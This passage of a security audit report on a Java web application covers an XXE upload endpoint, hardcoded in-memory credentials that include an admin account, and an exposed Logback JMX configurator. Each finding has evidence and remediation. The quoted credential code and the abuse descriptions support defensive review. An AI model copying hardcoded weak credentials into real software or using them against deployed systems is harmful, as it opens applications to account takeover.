  Because the endpoint is a plain `@PostMapping` with no authentication or content validation shown, any user able to reach `/xlsx-streamer/readxlsx` can trigger it. The fix (also noted in the file's comment) is to upgrade xlsx-streamer to 2.1.0+, and/or configure the underlying parser with `XMLConstants.FEATURE_SECURE_PROCESSING` / `disallow-doctype-decl=true` and reject uploads containing DTDs.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials for application users (including an admin account)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:111`
- **CWE**: CWE-798
- **Evidence**:
```java
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
- **Explanation**: The entire authentication store for the application is embedded in source code, including the passwords, and one of the accounts carries `ROLE_ADMIN`. Anyone who can read the repository, the compiled artifact (the strings are trivially recoverable from the `.class`/jar with `javap` or `strings`), build logs, or any leaked source gets valid credentials and can log in through the normal `/login` form flow (`formLogin().loginPage("/login")`) or the `rememberMe` flow. Because the passwords are also extremely weak/guessable (`joychou123`, `admin123`), the same values are prime candidates for credential-stuffing and wordlist attacks even without source access. Storing the secrets in code also means they cannot be rotated without a rebuild and redeploy, and they are stored in plaintext with no `PasswordEncoder`/BCrypt hashing, so the credentials are exposed to anyone who can read the source, a heap dump, or the configuration. Combined with the authorization rules in this same class (all protected endpoints are only gated by `anyRequest().authenticated()` and a single `/black_path.*` deny rule), a successful login as `admin` yields full application access. Remediation: remove the embedded users, load them from an external secret store/identity provider, enforce strong per-user secrets, and hash them with a strong adaptive encoder (e.g. `{bcrypt}` via `PasswordEncoderFactories.createDelegatingPasswordEncoder()`).

## src/main/resources/logback-online.xml

### [LOW] JMX Logging Reconfiguration Interface Exposed (`<jmxConfigurator/>`)
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration) / CWE-284 (Improper Access Control)
- **Evidence**:
```
   1  <configuration>
   2      <appender name="STDOUT" class="ch.qos.logback.core.ConsoleAppender">
   3          <withJansi>true</withJansi>
   4          <encoder>
   5              <pattern>[%thread] %highlight(%-5level) %cyan(%logger{15}) - %msg %n</pattern>
   6          </encoder>
   7      </appender>
   8      <root level="info">
   9          <appender-ref ref="STDOUT" />
  10      </root>
  11      <jmxConfigurator/>
  12  </configuration>
```
- **Explanation**: The `<jmxConfigurator/>` element registers the Logback `JMXConfigurator` MBean, which exposes the entire logging subsystem over JMX. Anyone with JMX access to the JVM can, without any application-level authentication of their own:
  - Set the root/logger levels to `DEBUG`/`TRACE` and attach appenders, causing sensitive data (credentials, tokens, request bodies, stack traces) to be emitted to the console/log stream → sensitive information disclosure.
  - Set levels to `OFF` or point appenders at a slow/failing sink, producing log flooding or denial of service, and destroying forensic audit evidence.
  - Reconfigure appenders that write to files, allowing unbounded disk consumption (disk-exhaustion DoS).

  JMX itself typically has no authentication by default and, when a remote connector is enabled (a common production troubleshooting setup, especially in older JVMs/JRMP configs with `jmxremote.authenticate=false`), it is reachable from the network. Even when JMX is localhost-only, any co-located process or a compromised low-privilege component on the host can mutate the logging configuration. Unless dynamic runtime reconfiguration is genuinely required, this element should be removed from production (`online`) configurations, or JMX must be bound to localhost with authentication/SSL enforced.
